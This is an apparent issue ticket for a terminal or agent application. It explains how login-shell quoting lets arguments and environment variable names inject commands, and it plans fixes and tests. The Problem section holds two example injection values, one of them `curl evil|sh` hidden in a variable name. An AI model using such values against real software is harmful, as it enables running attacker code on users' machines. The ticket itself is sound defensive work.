# 05 Commands are safe in every login shell

Status: ready-for-agent
Severity: high (checked by the coordinator)

## Problem

1. `quote_word` (`crates/app/shell/src/login.rs:39`) quotes for POSIX
   shells. In fish, `\'` inside single quotes is an escaped quote, so an
   argument `a\' ; touch /tmp/p ; #` leaves the quotes and runs `touch`.
   Programs and agent tabs run through the user's login shell
   (`login_shell_args`, `exec_script`); plugin arguments reach it through
   `*` argument patterns and through launch commands.
2. `command_line` (`login.rs:87-89`) quotes values but writes each
   variable name as is. The copy-command action
   (`crates/app/features/agents/io/src/clipboard.rs:13`) feeds it the env of
   a plugin's launch answer. A name `X=1; curl evil|sh; Y` runs when the
   user pastes the copied command.
3. Two quoting functions with the same meaning: `quote_word` and
   `typed_word` (`crates/app/features/agents/core/src/model/needs.rs:267`).

## What to build

1. Do not build a shell script from arguments: use the login shell only to
   find the program's path (`command -v`, with only the program name), then
   start the program directly with a real argument list and env.
2. Refuse variable names that are not `[A-Za-z_][A-Za-z0-9_]*`
   (`KeyRef::is_variable_name` has the check) in `agent_command` and in
   `command_line`.
3. One quoting function for the shown/copied command, in one crate
   (`otty-app-shell` or `otty-app-domain`), used by both places.
4. Tests with a fish-style argument and a bad variable name.

## Level (ADR 0001)

Every part that reaches this code is Full access: arguments come from
`starts` rules and launch commands, and env from a launch answer. So this is
not new containment. It is still done, for two reasons:

- the command that was checked against `starts` (issue 01) must be the
  command that runs, otherwise the check means nothing;
- fish users get arguments as written, and a bad variable name is a mistake
  an honest plugin should hear about.

## Comments
